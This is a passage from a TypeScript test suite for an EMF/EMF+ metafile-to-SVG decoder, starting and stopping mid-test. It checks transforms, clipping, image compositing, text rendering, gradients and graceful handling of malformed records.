		const paths = Array.from(doc.getElementsByTagName("path"));
		const rotEllipse = paths.find((p) => p.getAttribute("fill") === "#e11d48");
		expect(rotEllipse?.getAttribute("d")).toMatch(/^M.*C.*C.*C.*C.*Z$/);

		// Dashed closed DrawLines polygon
		const dashedPoly = paths.find(
			(p) => p.getAttribute("stroke") === "#112233" && p.getAttribute("stroke-dasharray") !== null && p.getAttribute("d")?.endsWith("Z")
		);
		expect(dashedPoly).toBeDefined();
		expect(dashedPoly?.getAttribute("stroke-linecap")).toBe("round");
		expect(dashedPoly?.getAttribute("stroke-linejoin")).toBe("round");

		// Gradient-filled Bezier path
		const gradPath = paths.find((p) => (p.getAttribute("fill") ?? "").startsWith("url(#eg"));
		expect(gradPath?.getAttribute("d")).toContain("C");
		expect(gradPath?.getAttribute("d")?.endsWith("Z")).toBe(true);
	});

	it("applies Save/Restore, BeginContainer/EndContainer, pre/post world transforms, and SetClipRect/SetClipPath", () => {
		const emf = buildEmfFromRecords(200, 200, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				// Save state #1
				buildEmfPlusRecord(0x4025, 0, u32Buf([1])),
				// Translate(40, 20) then Scale(2, 2) [Prepend -> 2x+40, 2y+20]
				buildEmfPlusRecord(0x402d, 0, f32Buf([40, 20])),
				buildEmfPlusRecord(0x402e, 0, f32Buf([2, 2])),
				// SetClipRect(0, 0, 50, 30) -> SVG (40, 20, 100, 60)
				buildEmfPlusRecord(0x4032, 0, f32Buf([0, 0, 50, 30])),
				// FillRects(0, 0, 10, 10) -> SVG (40, 20, 20, 20) inside clip
				buildEmfPlusRecord(0x400a, 0x8000, concatBytes(u32Buf([0xffff0000, 1]), f32Buf([0, 0, 10, 10]))),
				// Post-multiply Translate(10, 5) via 0x2000 -> applies after Scale+Translate -> (40+10, 20+5) = (50, 25)
				buildEmfPlusRecord(0x402c, 0x2000, f32Buf([1, 0, 0, 1, 10, 5])),
				buildEmfPlusRecord(0x400a, 0x8000, concatBytes(u32Buf([0xff00ff00, 1]), f32Buf([0, 0, 10, 10]))),
				// Restore state #1 -> clears transform AND clip!
				buildEmfPlusRecord(0x4026, 0, u32Buf([1])),
				buildEmfPlusRecord(0x400a, 0x8000, concatBytes(u32Buf([0xff0000ff, 1]), f32Buf([5, 5, 10, 10]))),
				// BeginContainer mapping src(0,0,100,100) -> dest(100,50,50,50), plus SetClipPath
				buildEmfPlusRecord(0x4027, 2, concatBytes(f32Buf([100, 50, 50, 50, 0, 0, 100, 100]), u32Buf([2]))),
				buildPathObj(4, [[0, 0], [100, 0], [100, 100], [0, 100]], [0x00, 0x01, 0x01, 0x81]),
				buildEmfPlusRecord(0x4033, 4, new Uint8Array(0)),
				buildEmfPlusRecord(0x400a, 0x8000, concatBytes(u32Buf([0xffaa5500, 1]), f32Buf([0, 0, 100, 100]))),
				buildEmfPlusRecord(0x4029, 0, u32Buf([2])),
				buildEmfPlusEof(),
			]),
		]);

		const decoded = decodeMetafileToSvg(emf, "emf");
		expect(decoded.isFallback).toBe(false);
		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);

		const clipPaths = doc.getElementsByTagName("clipPath");
		expect(clipPaths).toHaveLength(2);

		const rects = Array.from(doc.getElementsByTagName("rect")).filter(
			(r) => r.parentElement?.tagName.toLowerCase() !== "clippath"
		);
		const red = rects.find((r) => r.getAttribute("fill") === "#ff0000");
		const green = rects.find((r) => r.getAttribute("fill") === "#00ff00");
		const blue = rects.find((r) => r.getAttribute("fill") === "#0000ff");
		const orange = rects.find((r) => r.getAttribute("fill") === "#aa5500");

		// Prepend Scale(2,2) + Translate(40,20) inside clip
		expect(red?.getAttribute("x")).toBe("40");
		expect(red?.getAttribute("y")).toBe("20");
		expect(red?.getAttribute("width")).toBe("20");
		expect(red?.parentElement?.getAttribute("clip-path")).toMatch(/^url\(#ec\d+\)$/);

		// Post-multiply Translate(10,5) shifts red position by (+10, +5) -> (50, 25)
		expect(green?.getAttribute("x")).toBe("50");
		expect(green?.getAttribute("y")).toBe("25");

		// After Restore(1): unclipped, untransformed at (5, 5, 10, 10)
		expect(blue?.getAttribute("x")).toBe("5");
		expect(blue?.getAttribute("y")).toBe("5");
		expect(blue?.parentElement?.tagName.toLowerCase()).toBe("svg");

		// Inside BeginContainer: (0,0,100,100) mapped to (100,50,50,50) with SetClipPath
		expect(orange?.getAttribute("x")).toBe("100");
		expect(orange?.getAttribute("y")).toBe("50");
		expect(orange?.getAttribute("width")).toBe("50");
		expect(orange?.getAttribute("height")).toBe("50");
		expect(orange?.parentElement?.getAttribute("clip-path")).toMatch(/^url\(#ec\d+\)$/);
	});

	it("renders multi-image, cropped DrawImage, and parallelogram DrawImagePoints as SVG while keeping single full-frame fast path", () => {
		const pngA = rgbaToPngBytes(
			new Uint8Array([255, 0, 0, 255, 0, 255, 0, 255, 0, 0, 255, 255, 255, 255, 0, 255]),
			2,
			2
		);
		const pngB = rgbaToPngBytes(new Uint8Array(4 * 4 * 4).fill(180), 4, 4);
		const objA = buildEmfPlusBitmapObjectData(2, 2, 0, 0, 1, pngA);
		const objB = buildEmfPlusBitmapObjectData(4, 4, 0, 0, 1, pngB);
		// Split objB across 2 continued chunks (0x8000) to verify multi-chunk continuation in composite renderer
		const splitAt = Math.floor(objB.byteLength / 2);
		const objBChunk1 = buildEmfPlusRecord(0x4008, 0x8000 | (5 << 8) | 2, concatBytes(u32Buf([objB.byteLength]), objB.subarray(0, splitAt)));
		const objBChunk2 = buildEmfPlusRecord(0x4008, (5 << 8) | 2, objB.subarray(splitAt));

		// 1) Composite 2-image EMF+
		const multiImgEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4008, (5 << 8) | 1, objA),
				objBChunk1,
				objBChunk2,
				buildDrawImageRec(1, [0, 0, 2, 2], [0, 0, 90, 100]),
				buildDrawImageRec(2, [0, 0, 4, 4], [110, 0, 90, 100]),
				buildEmfPlusEof(),
			]),
		]);
		expect(tryDecodeEmfPlusImage(multiImgEmf)).toBeNull();
		const multiRes = decodeMetafileToSvg(multiImgEmf, "emf");
		expect(multiRes.isFallback).toBe(false);
		expect(multiRes.rasterBytes).toBeUndefined();
		const multiDoc = new DOMParser().parseFromString(multiRes.svgString, "image/svg+xml");
		expect(multiDoc.getElementsByTagName("parsererror")).toHaveLength(0);
		const multiImgs = multiDoc.getElementsByTagName("image");
		expect(multiImgs).toHaveLength(2);
		expect(multiImgs[0]?.getAttribute("x")).toBe("0");
		expect(multiImgs[0]?.getAttribute("width")).toBe("90");
		expect(multiImgs[1]?.getAttribute("x")).toBe("110");
		expect(multiImgs[1]?.getAttribute("width")).toBe("90");
		expect(multiImgs[0]?.getAttribute("href")).not.toBe(multiImgs[1]?.getAttribute("href"));

		// 2) Cropped DrawImage (sub-rect 2x2 inside 4x4 image) -> composite SVG with clipPath + matrix
		const croppedEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4008, (5 << 8) | 2, objB),
				buildDrawImageRec(2, [1, 1, 2, 2], [0, 0, 200, 100]),
				buildEmfPlusEof(),
			]),
		]);
		expect(tryDecodeEmfPlusImage(croppedEmf)).toBeNull();
		const cropRes = decodeMetafileToSvg(croppedEmf, "emf");
		expect(cropRes.isFallback).toBe(false);
		expect(cropRes.rasterBytes).toBeUndefined();
		const cropDoc = new DOMParser().parseFromString(cropRes.svgString, "image/svg+xml");
		expect(cropDoc.getElementsByTagName("clipPath")).toHaveLength(1);
		expect(cropDoc.getElementsByTagName("image")[0]?.getAttribute("transform")).toContain("matrix(");

		// 3) Sheared parallelogram DrawImagePoints (0x401B)
		const paraEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4008, (5 << 8) | 2, objB),
				buildDrawImagePointsRec(2, [0, 0, 4, 4], [20, 10], [160, 25], [10, 90]),
				buildEmfPlusEof(),
			]),
		]);
		expect(tryDecodeEmfPlusImage(paraEmf)).toBeNull();
		const paraRes = decodeMetafileToSvg(paraEmf, "emf");
		expect(paraRes.isFallback).toBe(false);
		expect(paraRes.rasterBytes).toBeUndefined();
		const paraDoc = new DOMParser().parseFromString(paraRes.svgString, "image/svg+xml");
		expect(paraDoc.getElementsByTagName("image")[0]?.getAttribute("transform")).toContain("matrix(");

		// 4) Single uncropped full-frame DrawImage STILL uses fast native raster extraction
		const singleFullEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4008, (5 << 8) | 2, objB),
				buildDrawImageRec(2, [0, 0, 4, 4], [0, 0, 200, 100]),
				buildEmfPlusEof(),
			]),
		]);
		const fastImg = tryDecodeEmfPlusImage(singleFullEmf);
		expect(fastImg).not.toBeNull();
		expect(fastImg?.ext).toBe("png");
		const fastRes = decodeMetafileToSvg(singleFullEmf, "emf");
		expect(fastRes.isFallback).toBe(false);
		expect(fastRes.rasterExt).toBe("png");
		expect(fastRes.rasterBytes).toEqual(pngB);
	});

	it("renders EMF+ DrawString and DrawDriverString with cross-platform font stacks and legacy Symbol Unicode mapping", () => {
		const emf = buildEmfFromRecords(300, 160, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildSolidBrushObj(1, 0xff112233),
				buildFontObj(2, 18, "Helvetica Bold", { sizeUnit: 2, styleFlags: 0 }),
				buildStringFormatObj(3, 1, 1), // Center / Center
				buildDrawStringRec(2, 1, false, 3, [0, 0, 300, 50], "Vector Title"),
				buildFontObj(4, 16, "Symbol", { sizeUnit: 2, styleFlags: 0 }),
				buildDrawStringRec(4, 0xff000000, true, 0xffffffff, [10, 60, 200, 40], "aq"),
				// DrawDriverString with CmapLookup (0x01) | RealizedAdvance (0x04)
				buildDrawDriverStringRec(4, 0xff004488, true, 0x05, "W", [[10, 120]]),
				buildDrawDriverStringRec(2, 0xff000000, true, 0x01, "AB", [[10, 140], [150, 140]]),
				// Rotated DrawDriverString with explicit per-glyph positions -> preserves both rotation matrix and positions
				buildEmfPlusRecord(0x402a, 0, new Uint8Array(new Float32Array([0, 1, -1, 0, 200, 0]).buffer)),
				buildDrawDriverStringRec(2, 0xff000000, true, 0x01, "CD", [[10, 20], [150, 20]]),
				buildEmfPlusRecord(0x402b, 0, new Uint8Array(0)),
				// Multi-char RealizedAdvance + MatrixPresent -> matrix follows all GlyphCount serialized positions
				buildDrawDriverStringRec(2, 0xff000000, true, 0x05, "EF", [[10, 20], [30, 20]], [1, 0, 0, 1, 5, 0]),
				// DrawDriverString without CmapLookup (raw glyph indices) -> must be skipped safely
				buildDrawDriverStringRec(4, 0xff000000, true, 0x04, "AB", [[10, 140], [30, 140]]),
				buildEmfPlusEof(),
			]),
		]);

		expect(tryDecodeEmfPlusImage(emf)).toBeNull();
		const decoded = decodeMetafileToSvg(emf, "emf");
		expect(decoded.isFallback).toBe(false);
		expect(decoded.rasterBytes).toBeUndefined();

		const doc = new DOMParser().parseFromString(decoded.svgString, "image/svg+xml");
		expect(doc.getElementsByTagName("parsererror")).toHaveLength(0);
		const texts = doc.getElementsByTagName("text");
		expect(texts).toHaveLength(6);
		expect(texts[3]?.textContent).toBe("AB");
		expect(texts[3]?.children[0]?.getAttribute("x")).toBe("10");
		expect(texts[3]?.children[1]?.getAttribute("x")).toBe("150");
		expect(texts[4]?.textContent).toBe("CD");
		expect(texts[4]?.getAttribute("transform")).toBe("matrix(0 1 -1 0 200 0)");
		expect(texts[4]?.children[0]?.getAttribute("x")).toBe("10");
		expect(texts[4]?.children[1]?.getAttribute("x")).toBe("150");
		expect(texts[5]?.textContent).toBe("EF");
		expect(texts[5]?.getAttribute("x")).toBe("15");
		expect(texts[5]?.getAttribute("y")).toBe("20");
		expect(texts[5]?.getAttribute("transform")).toBeNull();

		// 1) Helvetica Bold -> cross-platform sans stack + inferred weight 700 + centered layout
		expect(texts[0]?.textContent).toBe("Vector Title");
		expect(texts[0]?.getAttribute("fill")).toBe("#112233");
		expect(texts[0]?.getAttribute("font-family")).toBe(
			"'Helvetica Neue', Helvetica, Arial, 'Liberation Sans', sans-serif"
		);
		expect(texts[0]?.getAttribute("font-weight")).toBe("700");
		expect(texts[0]?.getAttribute("text-anchor")).toBe("middle");
		expect(texts[0]?.getAttribute("dominant-baseline")).toBe("central");

		// 2) Symbol "aq" -> Unicode "αθ" with cross-platform math symbol font stack
		expect(texts[1]?.textContent).toBe("αθ");
		expect(texts[1]?.getAttribute("font-family")).toContain("Cambria Math");
		expect(texts[1]?.getAttribute("font-family")).not.toBe("Symbol");

		// 3) DrawDriverString Symbol "W" -> Unicode "Ω" with baseline alignment
		expect(texts[2]?.textContent).toBe("Ω");
		expect(texts[2]?.getAttribute("fill")).toBe("#004488");
		expect(texts[2]?.getAttribute("dominant-baseline")).toBe("alphabetic");
	});

	it("falls back gracefully on empty or malformed EMF+ and rescues hybrid EMF/EMF+ when GDI output is blank", () => {
		// 1) Empty EMF+ (only Header + transparent Clear + EndOfFile)
		const emptyEmfPlus = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4009, 0, u32Buf([0x00ffffff])),
				buildEmfPlusEof(),
			]),
		]);
		expect(tryDecodeEmfPlusImage(emptyEmfPlus)).toBeNull();
		expect(tryRenderCompositeEmfPlusSvg(emptyEmfPlus, parseEmfHeaderDimensions(emptyEmfPlus))).toBeNull();
		const emptyDecoded = decodeMetafileToSvg(emptyEmfPlus, "emf");
		expect(emptyDecoded.isFallback).toBe(true);
		expect(emptyDecoded.svgString).toContain("<svg");

		// 2) Malformed/truncated EMF+ records never throw
		const malformedEmfPlus = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				new Uint8Array([0x0a, 0x40, 0x00, 0x80, 0x04, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0xff]),
				new Uint8Array([0x08, 0x40, 0x03, 0x03, 0x10, 0x00, 0x00, 0x00, 0x04, 0x00, 0x00, 0x00, 0xff, 0xff, 0xff, 0x7f]),
			]),
		]);
		expect(() => tryRenderCompositeEmfPlusSvg(malformedEmfPlus, parseEmfHeaderDimensions(malformedEmfPlus))).not.toThrow();
		expect(tryRenderCompositeEmfPlusSvg(malformedEmfPlus, parseEmfHeaderDimensions(malformedEmfPlus))).toBeNull();
		const malformedDecoded = decodeMetafileToSvg(malformedEmfPlus, "emf");
		expect(malformedDecoded.isFallback).toBe(true);

		// 3) Hybrid EMF/EMF+: GDI has an empty/unrendered GDI draw record (e.g. ETO_GLYPH_INDEX text only),
		// so GDI produces blank SVG -> rescueEmf() renders the composite EMF+ shapes!
		const glyphTextRec = new Uint8Array(80);
		const gv = new DataView(glyphTextRec.buffer);
		gv.setUint32(0, 84, true); // EMR_EXTTEXTOUTW (extended GDI draw record)
		gv.setUint32(4, 80, true);
		gv.setUint32(44, 1, true);
		gv.setUint32(48, 76, true);
		gv.setUint32(52, 0x10, true); // ETO_GLYPH_INDEX -> skipped by extended GDI renderer
		const hybridEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x400a, 0x8000, concatBytes(u32Buf([0xff0ea5e9, 1]), f32Buf([10, 10, 80, 40]))),
				buildEmfPlusEof(),
			]),
			glyphTextRec,
		]);
		const hybridDecoded = decodeMetafileToSvg(hybridEmf, "emf");
		expect(hybridDecoded.isFallback).toBe(false);
		expect(hybridDecoded.svgString).toContain("#0ea5e9");
	});

	it("enforces empty SetClipRect regions and replaces prior artwork on Clear", () => {
		const fillRect = (argb: number, x: number, y: number, w: number, h: number): Uint8Array =>
			buildEmfPlusRecord(0x400a, 0x8000, concatBytes(u32Buf([argb, 1]), f32Buf([x, y, w, h])));

		// 1) Empty SetClipRect(0,0,0,0) in Replace (mode 0) suppresses drawing until ResetClip
		const clipEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4032, 0x0000, f32Buf([0, 0, 0, 0])), // Replace with empty rect
				fillRect(0xffff0000, 10, 10, 80, 40), // must be clipped away
				buildEmfPlusRecord(0x4031, 0, new Uint8Array(0)), // ResetClip
				fillRect(0xff00aa00, 20, 20, 60, 30), // must render
				buildEmfPlusRecord(0x4032, 0x0100, f32Buf([0, 0, 50, 0])), // Intersect with empty rect
				fillRect(0xff0000ff, 5, 5, 40, 20), // must be clipped away
				buildEmfPlusEof(),
			]),
		]);
		const clipSvg = decodeMetafileToSvg(clipEmf, "emf").svgString;
		expect(clipSvg).not.toContain("#ff0000");
		expect(clipSvg).toContain("#00aa00");
		expect(clipSvg).not.toContain("#0000ff");

		// 1b) Unioning onto an unrestricted clip leaves clipping unrestricted (no clipPath added)
		const unionUnrestrictedEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4032, 0x0200, f32Buf([0, 0, 10, 10])), // Union onto unrestricted clip
				fillRect(0xff123456, 50, 50, 80, 40),
				buildEmfPlusEof(),
			]),
		]);
		const unionSvg = decodeMetafileToSvg(unionUnrestrictedEmf, "emf").svgString;
		expect(unionSvg).toContain("#123456");
		expect(unionSvg).not.toContain("<clipPath");

		// 1b2) Unioning onto a finite clip combines both regions into one clipPath (and distributes across intersections)
		const unionFiniteEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4032, 0x0000, f32Buf([0, 0, 20, 20])), // Replace with (0,0,20,20)
				buildEmfPlusRecord(0x4032, 0x0200, f32Buf([100, 0, 20, 20])), // Union with (100,0,20,20)
				fillRect(0xff1188ee, 100, 0, 20, 20),
				buildEmfPlusEof(),
			]),
		]);
		const unionFiniteDoc = new DOMParser().parseFromString(decodeMetafileToSvg(unionFiniteEmf, "emf").svgString, "image/svg+xml");
		const unionRect = Array.from(unionFiniteDoc.getElementsByTagName("rect")).find((r) => r.getAttribute("fill") === "#1188ee");
		const unionClipId = unionRect?.parentElement?.getAttribute("clip-path")?.match(/^url\(#([^)]+)\)$/)?.[1];
		expect(unionClipId).toBeDefined();
		const activeClipEl = Array.from(unionFiniteDoc.getElementsByTagName("clipPath")).find((c) => c.getAttribute("id") === unionClipId);
		const clipRects = activeClipEl ? Array.from(activeClipEl.getElementsByTagName("rect")) : [];
		expect(clipRects).toHaveLength(2);
		expect(clipRects.map((r) => r.getAttribute("x"))).toEqual(["0", "100"]);

		// 1c) Replacing an object slot with an unsupported object type invalidates the stale object
		const staleSlotEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildSolidBrushObj(1, 0xffff0000),
				// Brush type 2 (TextureBrush, unsupported) in same slot 1 -> invalidates red brush
				buildEmfPlusRecord(0x4008, (1 << 8) | 1, u32Buf([0xdbc01002, 2, 0, 0])),
				buildEmfPlusRecord(0x400a, 0x0000, concatBytes(u32Buf([1, 1]), f32Buf([10, 10, 80, 40]))),
				fillRect(0xff00aa00, 100, 10, 50, 40),
				buildEmfPlusEof(),
			]),
		]);
		const staleSlotSvg = decodeMetafileToSvg(staleSlotEmf, "emf").svgString;
		expect(staleSlotSvg).not.toContain("#ff0000");
		expect(staleSlotSvg).toContain("#00aa00");

		// 1d) tryDecodeEmfPlusImage captures the drawn image at draw time even if the slot is later overwritten
		const imgA = buildEmfPlusRecord(0x4008, (5 << 8) | 1, buildEmfPlusBitmapObjectData(1, 1, 4, 0x26200a, 0, new Uint8Array([0, 0, 255, 255])));
		const imgB = buildEmfPlusRecord(0x4008, (5 << 8) | 1, buildEmfPlusBitmapObjectData(1, 1, 4, 0x26200a, 0, new Uint8Array([255, 0, 0, 255])));
		const draw1 = buildEmfPlusRecord(0x401a, 1, concatBytes(u32Buf([0xffffffff, 2]), f32Buf([0, 0, 1, 1, 0, 0, 200, 100])));
		const slotReuseEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([buildEmfPlusHeader(96, 96), imgA, draw1, imgB, buildEmfPlusEof()]),
		]);
		const fastImg = tryDecodeEmfPlusImage(slotReuseEmf);
		const onlyImgA = tryDecodeEmfPlusImage(
			buildEmfFromRecords(200, 100, 0, 0, [buildEmrCommentEmfPlus([buildEmfPlusHeader(96, 96), imgA, draw1, buildEmfPlusEof()])])
		);
		expect(fastImg).not.toBeNull();
		expect(onlyImgA).not.toBeNull();
		expect(Array.from(fastImg!.bytes)).toEqual(Array.from(onlyImgA!.bytes));

		// 1e) DrawString wraps long text to layout width unless StringFormatNoWrap (0x1000) is set,
		// clips to layout rect unless StringFormatNoClip (0x4000) is set, and respects StringFormatLineLimit (0x2000)
		const noWrapNoClipSf = buildEmfPlusRecord(0x4008, (7 << 8) | 5, u32Buf([0xdbc01002, 0x5000, 0x0409, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]));
		const lineLimitSf = buildEmfPlusRecord(0x4008, (7 << 8) | 6, u32Buf([0xdbc01002, 0x2000, 0x0409, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]));
		const wrapEmf = buildEmfFromRecords(200, 120, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildFontObj(2, 14, "Arial", { sizeUnit: 2, styleFlags: 0 }),
				noWrapNoClipSf,
				lineLimitSf,
				buildDrawStringRec(2, 0xff000000, true, 0xffffffff, [0, 0, 45, 80], "alpha beta gamma delta"),
				buildDrawStringRec(2, 0xff000000, true, 5, [0, 80, 45, 30], "alpha beta gamma delta"),
				buildDrawStringRec(2, 0xff000000, true, 6, [60, 0, 120, 20], "one\ntwo\nthree"),
				buildEmfPlusEof(),
			]),
		]);
		const wrapDoc = new DOMParser().parseFromString(decodeMetafileToSvg(wrapEmf, "emf").svgString, "image/svg+xml");
		const wrapTexts = wrapDoc.getElementsByTagName("text");
		expect(wrapTexts).toHaveLength(3);
		expect(wrapTexts[0]?.getElementsByTagName("tspan").length).toBeGreaterThan(1);
		expect(wrapTexts[0]?.parentElement?.getAttribute("clip-path")).toMatch(/^url\(#ec\d+\)$/);
		expect(wrapTexts[1]?.getElementsByTagName("tspan").length).toBe(0);
		expect(wrapTexts[1]?.parentElement?.tagName).toBe("svg"); // NoClip -> not wrapped in clip <g>
		expect(wrapTexts[2]?.textContent).toBe("one"); // LineLimit fits only 1 line inside 20px height at 14px*1.2=16.8px lineStep

		// 1f) Reflected text transform preserves signed affine matrix (m11=-1, m22=1)
		const reflectedEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildFontObj(2, 14, "Arial", { sizeUnit: 2, styleFlags: 0 }),
				buildEmfPlusRecord(0x402a, 0, f32Buf([-1, 0, 0, 1, 100, 0])),
				buildDrawStringRec(2, 0xff000000, true, 0xffffffff, [10, 20, 60, 30], "Hi"),
				buildEmfPlusEof(),
			]),
		]);
		const reflectedDoc = new DOMParser().parseFromString(decodeMetafileToSvg(reflectedEmf, "emf").svgString, "image/svg+xml");
		const reflectedText = reflectedDoc.getElementsByTagName("text")[0];
		expect(reflectedText?.getAttribute("transform")).toBe("matrix(-1 0 0 1 180 0)");

		// 1g) Nonuniform horizontal scale(2, 1) measures layout width in pre-transform text space so wrapping triggers
		const scaledWrapEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildFontObj(2, 12, "Arial", { sizeUnit: 2, styleFlags: 0 }),
				buildEmfPlusRecord(0x402e, 0, f32Buf([2, 1])),
				buildDrawStringRec(2, 0xff000000, true, 0xffffffff, [0, 0, 40, 80], "aaaa aaaa"),
				buildEmfPlusEof(),
			]),
		]);
		const scaledWrapDoc = new DOMParser().parseFromString(decodeMetafileToSvg(scaledWrapEmf, "emf").svgString, "image/svg+xml");
		expect(scaledWrapDoc.getElementsByTagName("text")[0]?.getElementsByTagName("tspan").length).toBeGreaterThan(1);

		// 1h) Nonuniform scale(2, 1) preserves full affine transform on LinearGradient via gradientTransform
		const scaledGradEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildLinearGradientBrushObj(1, [0, 0, 100, 100], 0xffff0000, 0xff0000ff),
				buildEmfPlusRecord(0x402e, 0, f32Buf([2, 1])),
				buildEmfPlusRecord(0x400a, 0x0000, concatBytes(u32Buf([1, 1]), f32Buf([0, 0, 100, 100]))),
				buildEmfPlusEof(),
			]),
		]);
		const scaledGradDoc = new DOMParser().parseFromString(decodeMetafileToSvg(scaledGradEmf, "emf").svgString, "image/svg+xml");
		const scaledGrad = scaledGradDoc.getElementsByTagName("linearGradient")[0];
		expect(scaledGrad?.getAttribute("x1")).toBe("0");
		expect(scaledGrad?.getAttribute("y1")).toBe("0");
		expect(scaledGrad?.getAttribute("x2")).toBe("100");
		expect(scaledGrad?.getAttribute("y2")).toBe("100");
		expect(scaledGrad?.getAttribute("gradientTransform")).toBe("matrix(2 0 0 1 0 0)");

		// 1i) Nonuniform scale(2, 1) on a world-unit pen preserves local path + stroke-width and applies element transform
		const scaledStrokeEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildPenObj(1, 10, 0xff000000),
				buildEmfPlusRecord(0x402e, 0, f32Buf([2, 1])),
				buildEmfPlusRecord(0x400d, 1, concatBytes(u32Buf([2]), f32Buf([0, 50, 100, 50]))),
				buildEmfPlusEof(),
			]),
		]);
		const scaledStrokeDoc = new DOMParser().parseFromString(decodeMetafileToSvg(scaledStrokeEmf, "emf").svgString, "image/svg+xml");
		const scaledLine = scaledStrokeDoc.getElementsByTagName("path")[0];
		expect(scaledLine?.getAttribute("d")).toBe("M0 50L100 50");
		expect(scaledLine?.getAttribute("stroke-width")).toBe("10");
		expect(scaledLine?.getAttribute("transform")).toBe("matrix(2 0 0 1 0 0)");

		// 1j) FillPolygon honors winding flag (0x2000) -> fill-rule="nonzero" vs default "evenodd"
		const polyPts = f32Buf([10, 10, 90, 10, 90, 90, 10, 90]);
		const polyEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x400c, 0xa000, concatBytes(u32Buf([0xffff0000, 4]), polyPts)),
				buildEmfPlusRecord(0x400c, 0x8000, concatBytes(u32Buf([0xff0000ff, 4]), polyPts)),
				buildEmfPlusEof(),
			]),
		]);
		const polyDoc = new DOMParser().parseFromString(decodeMetafileToSvg(polyEmf, "emf").svgString, "image/svg+xml");
		const polyPaths = polyDoc.getElementsByTagName("path");
		expect(polyPaths[0]?.getAttribute("fill-rule")).toBe("nonzero");
		expect(polyPaths[1]?.getAttribute("fill-rule")).toBe("evenodd");

		// 1k) EmfPlusPath with R flag (0x0800) decodes relative coordinates AND RLE path point types
		const rlePathData = concatBytes(
			u32Buf([0xdbc01002, 4, 0x0800]),
			new Uint8Array([
				10, 10, // (10, 10)
				20, 0, // (30, 10)
				0, 20, // (30, 30)
				0x6c, 0, // (-20, 0) -> (10, 30)
				1, 0x00, // RLE: 1x Start
				2, 0x01, // RLE: 2x Line
				1, 0x81, // RLE: 1x Line|CloseSubpath
			])
		);
		const rleEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildEmfPlusRecord(0x4008, (3 << 8) | 1, rlePathData),
				buildEmfPlusRecord(0x4014, 0x8001, u32Buf([0xff22aa44])),
				buildEmfPlusEof(),
			]),
		]);
		const rleDoc = new DOMParser().parseFromString(decodeMetafileToSvg(rleEmf, "emf").svgString, "image/svg+xml");
		expect(rleDoc.getElementsByTagName("path")[0]?.getAttribute("d")).toBe("M10 10L30 10L30 30L10 30Z");

		// 1l) UnitPixel font scales with SetPageTransform while physical UnitPoint font does not
		const pageFontEmf = buildEmfFromRecords(200, 100, 0, 0, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				buildFontObj(2, 12, "Arial", { sizeUnit: 2, styleFlags: 0 }),
				buildFontObj(3, 12, "Arial", { sizeUnit: 3, styleFlags: 0 }),
				buildEmfPlusRecord(0x4030, 2, f32Buf([2])), // SetPageTransform(UnitPixel, 2)
				buildDrawStringRec(2, 0xff000000, true, 0xffffffff, [0, 0, 80, 40], "Px"),
				buildDrawStringRec(3, 0xff000000, true, 0xffffffff, [0, 40, 80, 40], "Pt"),
				buildEmfPlusEof(),
			]),
		]);
		const pageFontDoc = new DOMParser().parseFromString(decodeMetafileToSvg(pageFontEmf, "emf").svgString, "image/svg+xml");
		const pageTexts = pageFontDoc.getElementsByTagName("text");
		expect(pageTexts[0]?.getAttribute("font-size")).toBe("24");
		expect(pageTexts[1]?.getAttribute("font-size")).toBe("16");

		// 2) Transparent Clear erases prior shapes; translucent Clear replaces prior shapes
		const clearTransparentEmf = buildEmfFromRecords(200, 100, 5080, 2540, [
			buildEmrCommentEmfPlus([
				buildEmfPlusHeader(96, 96),
				fillRect(0xffff0000, 10, 10, 80, 40),
